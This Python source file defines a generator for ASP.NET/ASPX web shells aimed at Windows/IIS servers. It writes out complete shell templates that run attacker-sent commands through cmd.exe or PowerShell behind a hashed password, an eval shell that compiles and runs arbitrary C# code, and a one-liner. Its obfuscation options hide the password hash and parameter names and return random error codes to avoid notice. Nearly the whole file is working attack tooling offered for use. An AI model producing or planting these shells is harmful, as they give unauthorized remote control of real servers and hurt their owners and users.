"""
ASP.NET/ASPX web shell generator with obfuscation.

Generates C# ASPX shells for Windows/IIS servers.
"""

import base64
import random

from .base_generator import BaseShellGenerator


class ASPXShellGenerator(BaseShellGenerator):
    """Generate ASP.NET/ASPX web shells."""

    def get_language_name(self) -> str:
        return "ASP.NET/ASPX"

    def get_file_extension(self) -> str:
        return ".aspx"

    def _create_password_check_csharp(self) -> str:
        """Create C# password verification code."""
        pass_var = self.var_names["pass"]
        hash_var = self.var_names["hash"]
        pass_hash = self._get_password_hash("md5")

        if self.obfuscation_level == 0:
            return f"""
string {hash_var} = "{pass_hash}";
if (Request.Form["{pass_var}"] == null ||
    GetMD5(Request.Form["{pass_var}"]) != {hash_var})
{{
    Response.End();
}}"""

        elif self.obfuscation_level == 1:
            hash_b64 = base64.b64encode(pass_hash.encode()).decode()
            return f"""
string {hash_var} = Encoding.UTF8.GetString(Convert.FromBase64String("{hash_b64}"));
if (Request.Form["{pass_var}"] == null ||
    GetMD5(Request.Form["{pass_var}"]) != {hash_var})
{{
    Response.StatusCode = 404;
    Response.End();
}}"""

        else:  # Advanced
            hash_method = random.choice(["MD5", "SHA1"])
            if hash_method == "SHA1":
                pass_hash = self._get_password_hash("sha1")

            hash_b64 = base64.b64encode(pass_hash.encode()).decode()
            param_b64 = base64.b64encode(pass_var.encode()).decode()

            return f"""
string {hash_var} = Encoding.UTF8.GetString(Convert.FromBase64String("{hash_b64}"));
string {pass_var} = Encoding.UTF8.GetString(Convert.FromBase64String("{param_b64}"));
if (Request.Form[{pass_var}] == null ||
    Get{hash_method}(Request.Form[{pass_var}]) != {hash_var})
{{
    Response.StatusCode = new Random().Next(400, 500);
    Response.End();
}}"""

    def _create_exec_code_csharp(self, shell_type: str = "basic") -> str:
        """Create C# command execution code."""
        cmd_var = self.var_names["cmd"]
        result_var = self.var_names["result"]

        if shell_type == "basic":
            return f"""
if (Request.Form["{cmd_var}"] != null)
{{
    string {result_var} = ExecuteCommand(Request.Form["{cmd_var}"]);
    Response.Write({result_var});
}}"""

        elif shell_type == "stealth":
            return f"""
if (Request.Form["{cmd_var}"] != null)
{{
    string {result_var} = "";
    try
    {{
        {result_var} = ExecuteCommand(Request.Form["{cmd_var}"]);
    }}
    catch
    {{
        try
        {{
            {result_var} = ExecutePowerShell(Request.Form["{cmd_var}"]);
        }}
        catch {{ }}
    }}
    Response.Write({result_var});
}}"""

        elif shell_type == "advanced":
            return f"""
if (Request.Form["{cmd_var}"] != null)
{{
    string cmd = Encoding.UTF8.GetString(Convert.FromBase64String(Request.Form["{cmd_var}"]));
    string {result_var} = ExecuteCommand(cmd);
    Response.Write(Convert.ToBase64String(Encoding.UTF8.GetBytes({result_var})));
}}"""

        return ""

    def generate_basic_shell(self) -> str:
        """Generate a basic ASPX shell."""
        pass_check = self._create_password_check_csharp()
        exec_code = self._create_exec_code_csharp("basic")

        shell = f"""<%@ Page Language="C#" %>
<%@ Import Namespace="System" %>
<%@ Import Namespace="System.IO" %>
<%@ Import Namespace="System.Diagnostics" %>
<%@ Import Namespace="System.Text" %>
<%@ Import Namespace="System.Security.Cryptography" %>

<script runat="server">
string GetMD5(string input)
{{
    using (MD5 md5 = MD5.Create())
    {{
        byte[] bytes = md5.ComputeHash(Encoding.UTF8.GetBytes(input));
        StringBuilder sb = new StringBuilder();
        foreach (byte b in bytes) sb.Append(b.ToString("x2"));
        return sb.ToString();
    }}
}}

string ExecuteCommand(string cmd)
{{
    ProcessStartInfo psi = new ProcessStartInfo();
    psi.FileName = "cmd.exe";
    psi.Arguments = "/c " + cmd;
    psi.RedirectStandardOutput = true;
    psi.UseShellExecute = false;
    psi.CreateNoWindow = true;

    Process proc = Process.Start(psi);
    string output = proc.StandardOutput.ReadToEnd();
    proc.WaitForExit();
    return output;
}}

void Page_Load(object sender, EventArgs e)
{{
{pass_check}
{exec_code}
}}
</script>"""
        return shell

    def generate_stealth_shell(self) -> str:
        """Generate a stealth ASPX shell."""
        pass_check = self._create_password_check_csharp()
        exec_code = self._create_exec_code_csharp("stealth")

        shell = f"""<%@ Page Language="C#" %>
<%@ Import Namespace="System" %>
<%@ Import Namespace="System.IO" %>
<%@ Import Namespace="System.Diagnostics" %>
<%@ Import Namespace="System.Text" %>
<%@ Import Namespace="System.Security.Cryptography" %>
<%@ Import Namespace="System.Management.Automation" %>
<%@ Import Namespace="System.Collections.ObjectModel" %>

<script runat="server">
string GetMD5(string input)
{{
    using (MD5 md5 = MD5.Create())
    {{
        byte[] bytes = md5.ComputeHash(Encoding.UTF8.GetBytes(input));
        StringBuilder sb = new StringBuilder();
        foreach (byte b in bytes) sb.Append(b.ToString("x2"));
        return sb.ToString();
    }}
}}

string GetSHA1(string input)
{{
    using (SHA1 sha = SHA1.Create())
    {{
        byte[] bytes = sha.ComputeHash(Encoding.UTF8.GetBytes(input));
        StringBuilder sb = new StringBuilder();
        foreach (byte b in bytes) sb.Append(b.ToString("x2"));
        return sb.ToString();
    }}
}}

string ExecuteCommand(string cmd)
{{
    ProcessStartInfo psi = new ProcessStartInfo();
    psi.FileName = "cmd.exe";
    psi.Arguments = "/c " + cmd;
    psi.RedirectStandardOutput = true;
    psi.UseShellExecute = false;
    psi.CreateNoWindow = true;

    Process proc = Process.Start(psi);
    string output = proc.StandardOutput.ReadToEnd();
    proc.WaitForExit();
    return output;
}}

string ExecutePowerShell(string cmd)
{{
    using (PowerShell ps = PowerShell.Create())
    {{
        ps.AddScript(cmd);
        Collection<PSObject> results = ps.Invoke();
        StringBuilder sb = new StringBuilder();
        foreach (PSObject obj in results)
        {{
            sb.AppendLine(obj.ToString());
        }}
        return sb.ToString();
    }}
}}

void Page_Load(object sender, EventArgs e)
{{
{pass_check}
{exec_code}
}}
</script>"""
        return shell

    def generate_advanced_shell(self) -> str:
        """Generate advanced ASPX shell with encoding."""
        pass_check = self._create_password_check_csharp()
        exec_code = self._create_exec_code_csharp("advanced")

        shell = f"""<%@ Page Language="C#" %>
<%@ Import Namespace="System" %>
<%@ Import Namespace="System.IO" %>
<%@ Import Namespace="System.Diagnostics" %>
<%@ Import Namespace="System.Text" %>
<%@ Import Namespace="System.Security.Cryptography" %>

<script runat="server">
string GetMD5(string input)
{{
    using (MD5 md5 = MD5.Create())
    {{
        byte[] bytes = md5.ComputeHash(Encoding.UTF8.GetBytes(input));
        StringBuilder sb = new StringBuilder();
        foreach (byte b in bytes) sb.Append(b.ToString("x2"));
        return sb.ToString();
    }}
}}

string GetSHA1(string input)
{{
    using (SHA1 sha = SHA1.Create())
    {{
        byte[] bytes = sha.ComputeHash(Encoding.UTF8.GetBytes(input));
        StringBuilder sb = new StringBuilder();
        foreach (byte b in bytes) sb.Append(b.ToString("x2"));
        return sb.ToString();
    }}
}}

string ExecuteCommand(string cmd)
{{
    ProcessStartInfo psi = new ProcessStartInfo();
    psi.FileName = "cmd.exe";
    psi.Arguments = "/c " + cmd;
    psi.RedirectStandardOutput = true;
    psi.UseShellExecute = false;
    psi.CreateNoWindow = true;

    Process proc = Process.Start(psi);
    string output = proc.StandardOutput.ReadToEnd();
    proc.WaitForExit();
    return output;
}}

void Page_Load(object sender, EventArgs e)
{{
{pass_check}
{exec_code}
}}
</script>"""
        return shell

    def generate_eval_shell(self) -> str:
        """Generate eval-based ASPX shell (C# code execution)."""
        pass_var = self.var_names["pass"]
        cmd_var = self.var_names["cmd"]
        pass_hash = self._get_password_hash("md5")

        shell = f"""<%@ Page Language="C#" %>
<%@ Import Namespace="Microsoft.CSharp" %>
<%@ Import Namespace="System.CodeDom.Compiler" %>
<%@ Import Namespace="System.Reflection" %>
<%@ Import Namespace="System.Text" %>
<%@ Import Namespace="System.Security.Cryptography" %>

<script runat="server">
string GetMD5(string input)
{{
    using (MD5 md5 = MD5.Create())
    {{
        byte[] bytes = md5.ComputeHash(Encoding.UTF8.GetBytes(input));
        StringBuilder sb = new StringBuilder();
        foreach (byte b in bytes) sb.Append(b.ToString("x2"));
        return sb.ToString();
    }}
}}

void Page_Load(object sender, EventArgs e)
{{
    if (Request.Form["{pass_var}"] == null || GetMD5(Request.Form["{pass_var}"]) != "{pass_hash}")
    {{
        Response.End();
        return;
    }}

    if (Request.Form["{cmd_var}"] != null)
    {{
        try
        {{
            CSharpCodeProvider provider = new CSharpCodeProvider();
            CompilerParameters parameters = new CompilerParameters();
            parameters.GenerateInMemory = true;

            string code = @"
                using System;
                public class DynamicClass {{
                    public static object Execute() {{
                        " + Request.Form["{cmd_var}"] + @"
                        return null;
                    }}
                }}";

            CompilerResults results = provider.CompileAssemblyFromSource(parameters, code);
            if (!results.Errors.HasErrors)
            {{
                object result = results.CompiledAssembly.GetType("DynamicClass").GetMethod("Execute").Invoke(null, null);
                if (result != null) Response.Write(result.ToString());
            }}
        }}
        catch (Exception ex)
        {{
            Response.Write(ex.Message);
        }}
    }}
}}
</script>"""
        return shell

    def generate_oneliner(self) -> str:
        """Generate one-liner ASPX shell."""
        pass_var = self.var_names["pass"]
        cmd_var = self.var_names["cmd"]
        pass_hash = self._get_password_hash("md5")

        return f"""<%@ Page Language="C#" %><%@ Import Namespace="System.Diagnostics" %><%@ Import Namespace="System.IO" %><%@ Import Namespace="System.Security.Cryptography" %><%@ Import Namespace="System.Text" %><% if(Request.Form["{pass_var}"]!=null && new StringBuilder().Append(BitConverter.ToString(MD5.Create().ComputeHash(Encoding.UTF8.GetBytes(Request.Form["{pass_var}"]))).Replace("-","").ToLower()).ToString()=="{pass_hash}"){{Process p=new Process();p.StartInfo.FileName="cmd.exe";p.StartInfo.Arguments="/c "+Request.Form["{cmd_var}"];p.StartInfo.RedirectStandardOutput=true;p.StartInfo.UseShellExecute=false;p.Start();Response.Write(p.StandardOutput.ReadToEnd());p.WaitForExit();}} %>"""
